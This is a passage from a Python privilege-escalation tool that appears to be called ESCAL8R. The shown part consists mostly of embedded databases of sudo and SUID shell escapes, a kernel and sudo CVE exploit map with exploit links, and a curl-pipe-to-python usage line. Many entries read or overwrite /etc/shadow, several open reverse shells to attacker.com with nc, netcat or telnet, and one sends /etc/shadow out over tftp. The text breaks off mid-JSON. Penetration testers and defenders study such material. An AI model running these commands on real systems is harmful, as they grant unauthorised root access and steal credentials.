#!/usr/bin/env python3
"""
╔═══════════════════════════════════════════════════════════╗
║  ESCAL8R - The Unified Linux Privilege Escalation Engine ║
║  Combines: LinEnum + LinPEAS + AutoLocalPrivilegeEscalation ║
╚═══════════════════════════════════════════════════════════╝

Version: 1.0.0
Author: Generated with Claude Code
Usage: curl http://yourserver.com/escal8r.py | python3
       python3 escal8r.py
"""

import os
import sys
import subprocess
import re
import json
import pwd
import grp
from pathlib import Path
from collections import defaultdict

# ============================================================================
# EMBEDDED DATABASES (Converted from JSON files)
# ============================================================================

GTFOBINS_DB = r"""{
  "_meta": {
    "description": "GTFOBins exploit database for SUID/SGID/sudo binaries",
    "source": "https://gtfobins.github.io/",
    "last_updated": "2025-11-05"
  },
  "aria2c": {
    "sudo": ["sudo aria2c --on-download-error=/bin/sh --on-download-start=/bin/sh http://x"],
    "suid": ["COMMAND='id'\n./aria2c --on-download-error=$COMMAND --on-download-start=$COMMAND http://x"],
    "shell": true,
    "file_read": false
  },
  "arp": {
    "sudo": ["sudo arp -v -f /etc/shadow"],
    "file_read": true,
    "shell": false
  },
  "ash": {
    "sudo": ["sudo ash"],
    "suid": ["./ash -p"],
    "shell": true
  },
  "awk": {
    "sudo": ["sudo awk 'BEGIN {system(\"/bin/sh\")}'"],
    "suid": ["./awk 'BEGIN {system(\"/bin/sh -p\")}'"],
    "shell": true,
    "file_read": true,
    "file_write": true
  },
  "base64": {
    "sudo": ["LFILE=/etc/shadow\nsudo base64 \"$LFILE\" | base64 --decode"],
    "suid": ["LFILE=/etc/shadow\n./base64 \"$LFILE\" | base64 --decode"],
    "file_read": true,
    "shell": false
  },
  "bash": {
    "sudo": ["sudo bash"],
    "suid": ["./bash -p"],
    "shell": true
  },
  "busybox": {
    "sudo": ["sudo busybox sh"],
    "suid": ["./busybox sh -p"],
    "shell": true
  },
  "cat": {
    "sudo": ["LFILE=/etc/shadow\nsudo cat \"$LFILE\""],
    "suid": ["LFILE=/etc/shadow\n./cat \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "chmod": {
    "sudo": ["LFILE=/etc/shadow\nsudo chmod 0777 \"$LFILE\""],
    "suid": ["LFILE=/etc/shadow\n./chmod 0777 \"$LFILE\""],
    "file_write": true,
    "shell": false
  },
  "chown": {
    "sudo": ["LFILE=/etc/shadow\nsudo chown $(id -u) \"$LFILE\""],
    "suid": ["LFILE=/etc/shadow\n./chown $(id -u) \"$LFILE\""],
    "file_write": true,
    "shell": false
  },
  "cp": {
    "sudo": ["LFILE=/etc/shadow\nTF=$(mktemp)\necho 'data' > $TF\nsudo cp $TF \"$LFILE\""],
    "suid": ["LFILE=/etc/shadow\nTF=$(mktemp)\necho 'data' > $TF\n./cp $TF \"$LFILE\""],
    "file_write": true,
    "shell": false
  },
  "csh": {
    "sudo": ["sudo csh"],
    "suid": ["./csh -b"],
    "shell": true
  },
  "curl": {
    "sudo": ["URL=http://attacker.com/file\nLFILE=/tmp/file\nsudo curl $URL -o $LFILE"],
    "file_write": true,
    "file_read": true,
    "shell": false
  },
  "cut": {
    "sudo": ["LFILE=/etc/shadow\nsudo cut -d '' -f1 \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "dash": {
    "sudo": ["sudo dash"],
    "suid": ["./dash -p"],
    "shell": true
  },
  "date": {
    "sudo": ["LFILE=/etc/shadow\nsudo date -f \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "dd": {
    "sudo": ["LFILE=/etc/shadow\nsudo dd if=\"$LFILE\""],
    "suid": ["LFILE=/etc/shadow\n./dd if=\"$LFILE\""],
    "file_read": true,
    "file_write": true,
    "shell": false
  },
  "diff": {
    "sudo": ["LFILE=/etc/shadow\nsudo diff --line-format=%L /dev/null \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "docker": {
    "sudo": ["sudo docker run -v /:/mnt --rm -it alpine chroot /mnt sh"],
    "group": ["docker run -v /:/mnt --rm -it alpine chroot /mnt sh"],
    "shell": true,
    "container_escape": true
  },
  "ed": {
    "sudo": ["sudo ed\n!/bin/sh"],
    "suid": ["./ed\n!/bin/sh -p"],
    "shell": true
  },
  "emacs": {
    "sudo": ["sudo emacs -Q -nw --eval '(term \"/bin/sh\")'"],
    "suid": ["./emacs -Q -nw --eval '(term \"/bin/sh -p\")'"],
    "shell": true
  },
  "env": {
    "sudo": ["sudo env /bin/sh"],
    "suid": ["./env /bin/sh -p"],
    "shell": true
  },
  "expand": {
    "sudo": ["LFILE=/etc/shadow\nsudo expand \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "expect": {
    "sudo": ["sudo expect -c 'spawn /bin/sh;interact'"],
    "suid": ["./expect -c 'spawn /bin/sh -p;interact'"],
    "shell": true
  },
  "find": {
    "sudo": ["sudo find . -exec /bin/sh \\; -quit"],
    "suid": ["./find . -exec /bin/sh -p \\; -quit"],
    "shell": true
  },
  "ftp": {
    "sudo": ["sudo ftp\n!/bin/sh"],
    "shell": true
  },
  "gawk": {
    "sudo": ["sudo gawk 'BEGIN {system(\"/bin/sh\")}'"],
    "shell": true
  },
  "gdb": {
    "sudo": ["sudo gdb -nx -ex '!sh' -ex quit"],
    "suid": ["./gdb -nx -ex '!sh -p' -ex quit"],
    "shell": true
  },
  "git": {
    "sudo": ["sudo git -p help\n!/bin/sh"],
    "suid": ["PAGER='/bin/sh -p -c /bin/sh -p' ./git -p help"],
    "shell": true
  },
  "grep": {
    "sudo": ["LFILE=/etc/shadow\nsudo grep '' \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "head": {
    "sudo": ["LFILE=/etc/shadow\nsudo head -c1G \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "iftop": {
    "sudo": ["sudo iftop\n!/bin/sh"],
    "shell": true
  },
  "ionice": {
    "sudo": ["sudo ionice /bin/sh"],
    "suid": ["./ionice /bin/sh -p"],
    "shell": true
  },
  "ip": {
    "sudo": ["LFILE=/etc/shadow\nsudo ip -force -batch \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "jjs": {
    "sudo": ["echo \"Java.type('java.lang.Runtime').getRuntime().exec('/bin/sh -c \\$@|sh _ echo sh <$(tty) >$(tty) 2>$(tty)').waitFor()\" | sudo jjs"],
    "shell": true
  },
  "jq": {
    "sudo": ["LFILE=/etc/shadow\nsudo jq -Rr . \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "ksh": {
    "sudo": ["sudo ksh"],
    "suid": ["./ksh -p"],
    "shell": true
  },
  "ld.so": {
    "sudo": ["sudo /lib/ld.so /bin/sh"],
    "suid": ["./ld.so /bin/sh -p"],
    "shell": true
  },
  "ldconfig": {
    "sudo": ["TF=$(mktemp -d)\necho \"$TF\" | sudo ldconfig -f -"],
    "suid": ["TF=$(mktemp -d)\necho \"$TF\" | ./ldconfig -f -"],
    "library_path": true
  },
  "less": {
    "sudo": ["sudo less /etc/profile\n!/bin/sh"],
    "suid": ["./less /etc/profile\n!/bin/sh -p"],
    "shell": true,
    "file_read": true
  },
  "lua": {
    "sudo": ["sudo lua -e 'os.execute(\"/bin/sh\")'"],
    "suid": ["./lua -e 'os.execute(\"/bin/sh -p\")'"],
    "shell": true
  },
  "make": {
    "sudo": ["COMMAND='/bin/sh'\nsudo make -s --eval=$'x:\\n\\t-'\"$COMMAND\""],
    "suid": ["COMMAND='/bin/sh -p'\n./make -s --eval=$'x:\\n\\t-'\"$COMMAND\""],
    "shell": true
  },
  "man": {
    "sudo": ["sudo man man\n!/bin/sh"],
    "suid": ["./man man\n!/bin/sh -p"],
    "shell": true
  },
  "more": {
    "sudo": ["sudo more /etc/profile\n!/bin/sh"],
    "suid": ["./more /etc/profile\n!/bin/sh -p"],
    "shell": true,
    "file_read": true
  },
  "mv": {
    "sudo": ["LFILE=/etc/shadow\nTF=$(mktemp)\nsudo mv \"$LFILE\" \"$TF\""],
    "file_write": true,
    "shell": false
  },
  "mysql": {
    "sudo": ["sudo mysql -e '\\! /bin/sh'"],
    "shell": true
  },
  "nano": {
    "sudo": ["sudo nano\n^R^X\nreset; sh 1>&0 2>&0"],
    "suid": ["./nano\n^R^X\nreset; sh -p 1>&0 2>&0"],
    "shell": true
  },
  "nawk": {
    "sudo": ["sudo nawk 'BEGIN {system(\"/bin/sh\")}'"],
    "shell": true
  },
  "nc": {
    "sudo": ["sudo nc -e /bin/sh attacker.com 4444"],
    "reverse_shell": true
  },
  "netcat": {
    "sudo": ["sudo netcat -e /bin/sh attacker.com 4444"],
    "reverse_shell": true
  },
  "nice": {
    "sudo": ["sudo nice /bin/sh"],
    "suid": ["./nice /bin/sh -p"],
    "shell": true
  },
  "nl": {
    "sudo": ["LFILE=/etc/shadow\nsudo nl -bn -w1 -s '' \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "nmap": {
    "sudo": ["TF=$(mktemp)\necho 'os.execute(\"/bin/sh\")' > $TF\nsudo nmap --script=$TF"],
    "suid": ["TF=$(mktemp)\necho 'os.execute(\"/bin/sh -p\")' > $TF\n./nmap --script=$TF"],
    "shell": true
  },
  "node": {
    "sudo": ["sudo node -e 'require(\"child_process\").spawn(\"/bin/sh\", {stdio: [0, 1, 2]})'"],
    "shell": true
  },
  "od": {
    "sudo": ["LFILE=/etc/shadow\nsudo od -An -c -w9999 \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "openssl": {
    "sudo": ["LFILE=/etc/shadow\nsudo openssl enc -in \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "perl": {
    "sudo": ["sudo perl -e 'exec \"/bin/sh\";'"],
    "suid": ["./perl -e 'exec \"/bin/sh -p\";'"],
    "shell": true
  },
  "pg": {
    "sudo": ["sudo pg /etc/profile\n!/bin/sh"],
    "shell": true,
    "file_read": true
  },
  "php": {
    "sudo": ["CMD=\"/bin/sh\"\nsudo php -r \"system('$CMD');\""],
    "suid": ["CMD=\"/bin/sh -p\"\n./php -r \"system('$CMD');\""],
    "shell": true
  },
  "python": {
    "sudo": ["sudo python -c 'import os; os.system(\"/bin/sh\")'"],
    "suid": ["./python -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'"],
    "shell": true
  },
  "python2": {
    "sudo": ["sudo python2 -c 'import os; os.system(\"/bin/sh\")'"],
    "suid": ["./python2 -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'"],
    "shell": true
  },
  "python3": {
    "sudo": ["sudo python3 -c 'import os; os.system(\"/bin/sh\")'"],
    "suid": ["./python3 -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'"],
    "shell": true
  },
  "readelf": {
    "sudo": ["LFILE=/etc/shadow\nsudo readelf -a @\"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "rlwrap": {
    "sudo": ["sudo rlwrap /bin/sh"],
    "suid": ["./rlwrap -H /dev/null /bin/sh -p"],
    "shell": true
  },
  "rpm": {
    "sudo": ["sudo rpm --eval '%{lua:os.execute(\"/bin/sh\")}'"],
    "shell": true
  },
  "rsync": {
    "sudo": ["sudo rsync -e 'sh -c \"sh 0<&2 1>&2\"' 127.0.0.1:/dev/null"],
    "suid": ["./rsync -e 'sh -p -c \"sh 0<&2 1>&2\"' 127.0.0.1:/dev/null"],
    "shell": true
  },
  "ruby": {
    "sudo": ["sudo ruby -e 'exec \"/bin/sh\"'"],
    "suid": ["./ruby -e 'Process::Sys.setuid(0); exec \"/bin/sh -p\"'"],
    "shell": true
  },
  "run-parts": {
    "sudo": ["sudo run-parts --new-session --regex '^sh$' /bin"],
    "suid": ["./run-parts --new-session --regex '^sh$' /bin --arg='-p'"],
    "shell": true
  },
  "rvim": {
    "sudo": ["sudo rvim -c ':py3 import os; os.execl(\"/bin/sh\", \"sh\", \"-c\", \"reset; exec sh\")'"],
    "shell": true
  },
  "scp": {
    "sudo": ["TF=$(mktemp)\necho 'sh 0<&2 1>&2' > $TF\nchmod +x \"$TF\"\nsudo scp -S $TF x y:"],
    "shell": true
  },
  "script": {
    "sudo": ["sudo script -q /dev/null"],
    "suid": ["./script -q /dev/null -c '/bin/sh -p'"],
    "shell": true
  },
  "sed": {
    "sudo": ["sudo sed -n '1e exec sh 1>&0' /etc/hosts"],
    "suid": ["./sed -n '1e exec sh -p 1>&0' /etc/hosts"],
    "shell": true,
    "file_read": true,
    "file_write": true
  },
  "setarch": {
    "sudo": ["sudo setarch $(arch) /bin/sh"],
    "suid": ["./setarch $(arch) /bin/sh -p"],
    "shell": true
  },
  "sh": {
    "sudo": ["sudo sh"],
    "suid": ["./sh -p"],
    "shell": true
  },
  "socat": {
    "sudo": ["sudo socat stdin exec:/bin/sh"],
    "suid": ["./socat stdin exec:'/bin/sh -p'"],
    "shell": true,
    "reverse_shell": true
  },
  "sort": {
    "sudo": ["LFILE=/etc/shadow\nsudo sort -m \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "sqlite3": {
    "sudo": ["sudo sqlite3 /dev/null '.shell /bin/sh'"],
    "suid": ["./sqlite3 /dev/null '.shell /bin/sh -p'"],
    "shell": true
  },
  "ssh": {
    "sudo": ["sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' x"],
    "shell": true
  },
  "start-stop-daemon": {
    "sudo": ["sudo start-stop-daemon -n $RANDOM -S -x /bin/sh"],
    "suid": ["./start-stop-daemon -n $RANDOM -S -x /bin/sh -- -p"],
    "shell": true
  },
  "strace": {
    "sudo": ["sudo strace -o /dev/null /bin/sh"],
    "suid": ["./strace -o /dev/null /bin/sh -p"],
    "shell": true
  },
  "systemctl": {
    "sudo": ["TF=$(mktemp).service\necho '[Service]\nType=oneshot\nExecStart=/bin/sh -c \"id > /tmp/output\"\n[Install]\nWantedBy=multi-user.target' > $TF\nsudo systemctl link $TF\nsudo systemctl enable --now $TF"],
    "shell": true
  },
  "tail": {
    "sudo": ["LFILE=/etc/shadow\nsudo tail -c1G \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "tar": {
    "sudo": ["sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh"],
    "suid": ["./tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec='/bin/sh -p'"],
    "shell": true
  },
  "taskset": {
    "sudo": ["sudo taskset 1 /bin/sh"],
    "suid": ["./taskset 1 /bin/sh -p"],
    "shell": true
  },
  "tclsh": {
    "sudo": ["sudo tclsh\nexec /bin/sh <@stdin >@stdout 2>@stderr"],
    "shell": true
  },
  "tee": {
    "sudo": ["LFILE=/etc/shadow\necho DATA | sudo tee -a \"$LFILE\""],
    "file_write": true,
    "shell": false
  },
  "telnet": {
    "sudo": ["RHOST=attacker.com\nRPORT=4444\nsudo telnet $RHOST $RPORT\n^]\n!/bin/sh"],
    "shell": true,
    "reverse_shell": true
  },
  "tftp": {
    "sudo": ["RHOST=attacker.com\nsudo tftp $RHOST\nput /etc/shadow /tmp/shadow"],
    "file_exfil": true
  },
  "time": {
    "sudo": ["sudo /usr/bin/time /bin/sh"],
    "suid": ["/usr/bin/time /bin/sh -p"],
    "shell": true
  },
  "timeout": {
    "sudo": ["sudo timeout 7d /bin/sh"],
    "suid": ["./timeout 7d /bin/sh -p"],
    "shell": true
  },
  "ul": {
    "sudo": ["LFILE=/etc/shadow\nsudo ul \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "unexpand": {
    "sudo": ["LFILE=/etc/shadow\nsudo unexpand -t99999999 \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "uniq": {
    "sudo": ["LFILE=/etc/shadow\nsudo uniq \"$LFILE\""],
    "file_read": true,
    "shell": false
  },
  "unshare": {
    "sudo": ["sudo unshare /bin/sh"],
    "suid": ["./unshare -r /bin/sh"],
    "shell": true,
    "namespace_escape": true
  },
  "vi": {
    "sudo": ["sudo vi -c ':!/bin/sh' /dev/null"],
    "suid": ["./vi -c ':py import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")' /dev/null"],
    "shell": true
  },
  "vim": {
    "sudo": ["sudo vim -c ':!/bin/sh'"],
    "suid": ["./vim -c ':py3 import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'"],
    "shell": true
  },
  "watch": {
    "sudo": ["sudo watch -x sh -c 'reset; exec sh 1>&0 2>&0'"],
    "suid": ["./watch -x sh -p -c 'reset; exec sh -p 1>&0 2>&0'"],
    "shell": true
  },
  "wget": {
    "sudo": ["URL=http://attacker.com/file\nLFILE=/tmp/file\nsudo wget $URL -O $LFILE"],
    "file_write": true,
    "file_read": true,
    "shell": false
  },
  "xargs": {
    "sudo": ["sudo xargs -a /dev/null sh"],
    "suid": ["./xargs -a /dev/null sh -p"],
    "shell": true
  },
  "xxd": {
    "sudo": ["LFILE=/etc/shadow\nsudo xxd \"$LFILE\" | xxd -r"],
    "file_read": true,
    "file_write": true,
    "shell": false
  },
  "zip": {
    "sudo": ["TF=$(mktemp -u)\nsudo zip $TF /etc/hosts -T -TT 'sh #'"],
    "suid": ["TF=$(mktemp -u)\n./zip $TF /etc/hosts -T -TT 'sh -p #'"],
    "shell": true
  },
  "zsh": {
    "sudo": ["sudo zsh"],
    "suid": ["./zsh"],
    "shell": true
  }
}
"""

KERNEL_EXPLOITS_DB = r"""{
  "_meta": {
    "description": "Linux kernel version to CVE/exploit mapping",
    "last_updated": "2025-11-05",
    "note": "Kernel ranges are approximate - always verify exploitability"
  },
  "exploits": [
    {
      "name": "DirtyPipe",
      "cve": "CVE-2022-0847",
      "kernel_min": "5.8",
      "kernel_max": "5.16.11",
      "description": "Local privilege escalation via pipe buffer overwrite",
      "severity": "critical",
      "exploit_url": "https://haxx.in/files/dirtypipez.c",
      "poc": "Available",
      "reliability": "high"
    },
    {
      "name": "Dirty Cow",
      "cve": "CVE-2016-5195",
      "kernel_min": "2.6.22",
      "kernel_max": "4.8.3",
      "description": "Race condition in memory subsystem (copy-on-write)",
      "severity": "critical",
      "exploit_url": "https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs",
      "poc": "Available",
      "reliability": "high",
      "notes": "Works on wide range of kernels 2007-2016"
    },
    {
      "name": "PwnKit (Polkit)",
      "cve": "CVE-2021-4034",
      "kernel_min": "2.6",
      "kernel_max": "5.17",
      "description": "Local privilege escalation in pkexec (polkit)",
      "severity": "critical",
      "exploit_url": "https://github.com/berdav/CVE-2021-4034",
      "poc": "Available",
      "reliability": "high",
      "notes": "Not kernel-specific, affects polkit package since 2009"
    },
    {
      "name": "Baron Samedit",
      "cve": "CVE-2021-3156",
      "kernel_min": "2.6",
      "kernel_max": "5.11",
      "description": "Heap-based buffer overflow in sudo",
      "severity": "critical",
      "exploit_url": "https://github.com/blasty/CVE-2021-3156",
      "poc": "Available",
      "reliability": "high",
      "notes": "Sudo versions 1.8.2-1.8.31p2 and 1.9.0-1.9.5p1"
    },
    {
      "name": "Dirty Cred",
      "cve": "CVE-2022-2588",
      "kernel_min": "5.8",
      "kernel_max": "5.18",
      "description": "Use-after-free in route4_change()",
      "severity": "high",
      "exploit_url": "https://github.com/Markakd/CVE-2022-2588",
      "poc": "Available",
      "reliability": "medium"
    },
    {
      "name": "Netfilter",
      "cve": "CVE-2023-32233",
      "kernel_min": "5.3",
      "kernel_max": "6.3.1",
      "description": "Use-after-free in Netfilter nf_tables",
      "severity": "high",
      "exploit_url": "https://github.com/Liuk3r/CVE-2023-32233",
      "poc": "Available",
      "reliability": "high"
    },
    {
      "name": "OverlayFS",
      "cve": "CVE-2021-3493",
      "kernel_min": "3.19",
      "kernel_max": "5.11",
      "description": "OverlayFS allows privilege escalation",
      "severity": "high",
      "exploit_url": "https://github.com/briskets/CVE-2021-3493",
      "poc": "Available",
      "reliability": "high"
    },
    {
      "name": "eBPF",
      "cve": "CVE-2017-16995",
      "kernel_min": "4.4",
      "kernel_max": "4.14.11",
      "description": "eBPF verifier privilege escalation",
      "severity": "high",
      "exploit_url": "https://www.exploit-db.com/exploits/45010",
      "poc": "Available",
      "reliability": "high"
    },
    {
      "name": "Mutepig",
      "cve": "CVE-2021-3489",
      "kernel_min": "5.10",
      "kernel_max": "5.11.15",
      "description": "Out-of-bounds write in eBPF subsystem",
      "severity": "high",
      "exploit_url": "https://github.com/chompie1337/Linux_LPE_eBPF_CVE-2021-3490",
      "poc": "Available",
      "reliability": "medium"
    },
    {
      "name": "Kernel Keyring",
      "cve": "CVE-2016-0728",
      "kernel_min": "3.8",
      "kernel_max": "4.4.1",
      "description": "Use-after-free in keyring facility",
      "severity": "high",
      "exploit_url": "https://www.exploit-db.com/exploits/39166",
      "poc": "Available",
      "reliability": "medium"
    },
    {
      "name": "PERF_EVENTS",
      "cve": "CVE-2013-2094",
      "kernel_min": "2.6.37",
      "kernel_max": "3.8.9",
      "description": "Integer overflow in perf_swevent_init()",
      "severity": "high",
      "exploit_url": "https://www.exploit-db.com/exploits/26131",
      "poc": "Available",
      "reliability": "high"
    },
    {
      "name": "DCCP",
      "cve": "CVE-2017-6074",
      "kernel_min": "2.6.18",
      "kernel_max": "4.9.11",
      "description": "Double-free in DCCP protocol",
      "severity": "high",
      "exploit_url": "https://www.exploit-db.com/exploits/41458",
      "poc": "Available",
      "reliability": "high"
    },
    {
      "name": "RDS",
      "cve": "CVE-2010-3904",
      "kernel_min": "2.6.30",
      "kernel_max": "2.6.36",
      "description": "RDS protocol privilege escalation",
      "severity": "high",
      "exploit_url": "https://www.exploit-db.com/exploits/15285",
      "poc": "Available",
      "reliability": "high"
    },
    {
      "name": "Half-Nelson",
      "cve": "CVE-2010-2959",
      "kernel_min": "2.6.0",
      "kernel_max": "2.6.36",
      "description": "Stack overflow in CAN BCM",
      "severity": "medium",
      "exploit_url": "https://www.exploit-db.com/exploits/17787",
      "poc": "Available",
      "reliability": "medium"
    },
    {
      "name": "Full-Nelson",
      "cve": "CVE-2010-4258",
      "kernel_min": "2.6.31",
      "kernel_max": "2.6.37",
      "description": "Integer overflow in do_exit()",
      "severity": "high",
      "exploit_url": "https://www.exploit-db.com/exploits/15704",
      "poc": "Available",
      "reliability": "medium"
    },
    {
      "name": "memodipper",
      "cve": "CVE-2012-0056",
      "kernel_min": "2.6.39",
      "kernel_max": "3.2.2",
      "description": "Proc filesystem mem write vulnerability",
      "severity": "high",
      "exploit_url": "https://www.exploit-db.com/exploits/18411",
      "poc": "Available",
      "reliability": "medium"
    },
    {
      "name": "american-sign-language",
      "cve": "CVE-2010-4347",
      "kernel_min": "2.6.0",
      "kernel_max": "2.6.36",
      "description": "Kernel integer overflow in acpi_system_write_wakeup_device",
      "severity": "medium",
      "exploit_url": "https://www.exploit-db.com/exploits/15774",
      "poc": "Available",
      "reliability": "low"
    },
    {
      "name": "Dirty Sock",
      "cve": "CVE-2019-7304",
      "kernel_min": "2.6",
      "kernel_max": "5.4",
      "description": "snapd API privilege escalation",
      "severity": "high",
      "exploit_url": "https://github.com/initstring/dirty_sock",
      "poc": "Available",
      "reliability": "high",
      "notes": "Not kernel-specific, affects snapd versions <2.37.1"
    },
    {
      "name": "Sudo Baron Samedit 2",
      "cve": "CVE-2023-22809",
      "kernel_min": "2.6",
      "kernel_max": "6.1",
      "description": "Privilege escalation via sudoedit",
      "severity": "high",
      "exploit_url": "https://github.com/n3m1dotsys/CVE-2023-22809-sudoedit-privesc",
      "poc": "Available",
      "reliability": "medium",
      "notes": "Sudo versions 1.8.0-1.9.12p1"
    },
    {
      "name": "GameOver(lay)",
      "cve": "CVE-2023-2640",
      "kernel_min": "5.11",
      "kernel_max": "6.2",
      "description": "Ubuntu OverlayFS privilege escalation",
      "severity": "high",
      "exploit_url": "https://github.com/g1vi/CVE-2023-2640-CVE-2023-32629",
      "poc": "Available",
      "reliability": "high",
      "notes": "Ubuntu-specific kernel modification"
    },
    {
      "name": "LoonyTunables",
      "cve": "CVE-2023-4911",
      "kernel_min": "2.6",
      "kernel_max": "6.5",
      "description": "Buffer overflow in glibc's ld.so GLIBC_TUNABLES",
      "severity": "critical",
      "exploit_url": "https://github.com/leesh3288/CVE-2023-4911",
      "poc": "Available",
      "reliability": "high",
      "notes": "glibc 2.34-2.38"
    },
    {
      "name": "Sequoia",
      "cve": "CVE-2021-33909",
      "kernel_min": "3.16",
      "kernel_max": "5.13.3",
      "description": "Size_t-to-int type conversion in fs/seq_file.c",
      "severity": "high",
      "exploit_url": "https://github.com/Liang2580/CVE-2021-33909",
      "poc": "Available",
      "reliability": "medium"
    },
    {
      "name": "Dirty Pagetable",
      "cve": "CVE-2022-2586",
      "kernel_min": "5.8",
      "kernel_max": "5.18.10",
      "description": "Use-after-free in nf_tables",
      "severity": "high",
      "exploit_url": "https://github.com/Markakd/CVE-2022-2586",
      "poc": "Available",
      "reliability": "medium"
    },
    {
      "name": "ModProbe Path",
      "cve": "N/A",
      "kernel_min": "2.6",
      "kernel_max": "6.5",
      "description": "Overwrite /proc/sys/kernel/modprobe with writable SUID",
      "severity": "medium",
      "exploit_url": "https://book.hacktricks.xyz/linux-hardening/privilege-escalation#modprobe-path",
      "poc": "Technique",
      "reliability": "low",
      "notes": "Requires existing SUID/capability"
    }
  ],
  "version_regex": {
    "pattern": "^(\\d+)\\.(\\d+)\\.(\\d+)",
    "description": "Extract major.minor.patch from kernel version string"
  }
}
"""

SUDO_EXPLOITS_DB = r"""{
  "_meta": {
    "description": "Sudo version to CVE/exploit mapping",
    "last_updated": "2025-11-05"
  },
  "exploits": [
    {
      "name": "Baron Samedit",
      "cve": "CVE-2021-3156",
      "version_min": "1.8.2",
      "version_max": "1.8.31p2",
      "affected_versions": ["1.8.2-1.8.31p2", "1.9.0-1.9.5p1"],
      "description": "Heap-based buffer overflow in sudo",
      "severity": "critical",
      "exploit_cmd": "sudoedit -s '\\' $(python3 -c 'print(\"A\"*1000)')",
      "exploit_url": "https://github.com/blasty/CVE-2021-3156",
      "reliability": "high",
      "notes": "Works on most distributions"
    },
    {
      "name": "Sudo Security Bypass",
      "cve": "CVE-2019-14287",
      "version_min": "1.8.0",
      "version_max": "1.8.27",
      "description": "Runas user -1 or 4294967295 bypasses restrictions",
      "severity": "high",
      "exploit_cmd": "sudo -u#-1 /bin/bash",
      "exploit_url": "N/A",
      "reliability": "high",
      "notes": "Requires (ALL, !root) in sudoers"
    },
    {
      "name": "Sudo Pwfeedback",
      "cve": "CVE-2019-18634",
      "version_min": "1.7.1",
      "version_max": "1.8.30",
      "description": "Buffer overflow when pwfeedback is enabled",
      "severity": "high",
      "exploit_cmd": "Requires pwfeedback enabled in sudoers",
      "exploit_url": "https://github.com/saleemrashid/sudo-cve-2019-18634",
      "reliability": "medium",
      "notes": "Only if pwfeedback option enabled"
    },
    {
      "name": "Sudo Sudoedit Bypass",
      "cve": "CVE-2023-22809",
      "version_min": "1.8.0",
      "version_max": "1.9.12p1",
      "description": "Privilege escalation via sudoedit",
      "severity": "high",
      "exploit_cmd": "sudoedit with EDITOR/SUDO_EDITOR manipulation",
      "exploit_url": "https://github.com/n3m1dotsys/CVE-2023-22809-sudoedit-privesc",
      "reliability": "medium",
      "notes": "Requires sudoedit permissions"
    },
    {
      "name": "Sudo Token Hijack",
      "cve": "CVE-2017-1000367",
      "version_min": "1.8.6p7",
      "version_max": "1.8.20",
      "description": "Privilege escalation via SELinux",
      "severity": "high",
      "exploit_cmd": "Requires SELinux enabled",
      "exploit_url": "https://www.exploit-db.com/exploits/42183",
      "reliability": "low",
      "notes": "SELinux-specific"
    },
    {
      "name": "Sudo Token Forgery",
      "cve": "CVE-2019-18634",
      "version_min": "1.7.1",
      "version_max": "1.8.25p1",
      "description": "Symlink attack on sudo timestamp",
      "severity": "medium",
      "exploit_cmd": "Race condition exploitation",
      "exploit_url": "N/A",
      "reliability": "low"
    },
    {
      "name": "Sudo Format String",
      "cve": "CVE-2012-0809",
      "version_min": "1.6.0",
      "version_max": "1.7.10p6",
      "description": "Format string vulnerability in sudo logging",
      "severity": "medium",
      "exploit_cmd": "Requires specific logging configuration",
      "exploit_url": "https://www.exploit-db.com/exploits/18436",
      "reliability": "low"
    },
    {
      "name": "Sudo LD_PRELOAD",
      "cve": "N/A",
      "version_min": "1.0",
      "version_max": "9.99",
      "description": "LD_PRELOAD preserved with env_keep",
      "severity": "high",
      "exploit_cmd": "sudo LD_PRELOAD=/path/to/malicious.so program",
      "exploit_url": "https://www.hackingarticles.in/linux-privilege-escalation-using-ld_preload/",
      "reliability": "medium",
      "notes": "Requires env_keep+=LD_PRELOAD in sudoers"
    },
    {
      "name": "Sudo LD_LIBRARY_PATH",
      "cve": "N/A",
      "version_min": "1.0",
      "version_max": "9.99",
      "description": "LD_LIBRARY_PATH preserved with env_keep",
      "severity": "high",
      "exploit_cmd": "sudo LD_LIBRARY_PATH=/path/to/malicious program",
      "exploit_url": "N/A",
      "reliability": "medium",
      "notes": "Requires env_keep+=LD_LIBRARY_PATH in sudoers"
    },
    {
      "name": "Sudo NOPASSWD Misconfiguration",
      "cve": "N/A",
      "version_min": "1.0",
      "version_max": "9.99",
      "description": "Dangerous NOPASSWD entries in sudoers",
      "severity": "varies",
      "exploit_cmd": "Depends on NOPASSWD command",
      "exploit_url": "N/A",
      "reliability": "high",
      "notes": "Configuration issue, not CVE"
    }
  ],
  "version_regex": {
    "pattern": "version (\\d+\\.\\d+\\.\\d+[a-z]?\\d*)",
    "description": "Extract version from 'sudo -V' output"
  },
  "dangerous_sudo_configs": [
    {
      "pattern": "env_keep.*LD_PRELOAD",
      "description": "LD_PRELOAD preserved in environment",
      "severity": "high",
      "exploit": "Load malicious shared library"
    },
    {
      "pattern": "env_keep.*LD_LIBRARY_PATH",
      "description": "LD_LIBRARY_PATH preserved in environment",
      "severity": "high",
      "exploit": "Library hijacking"
    },
    {
      "pattern": "NOPASSWD.*ALL",
      "description": "Passwordless sudo to all commands",
      "severity": "critical",
      "exploit": "Direct root access"
    },
    {
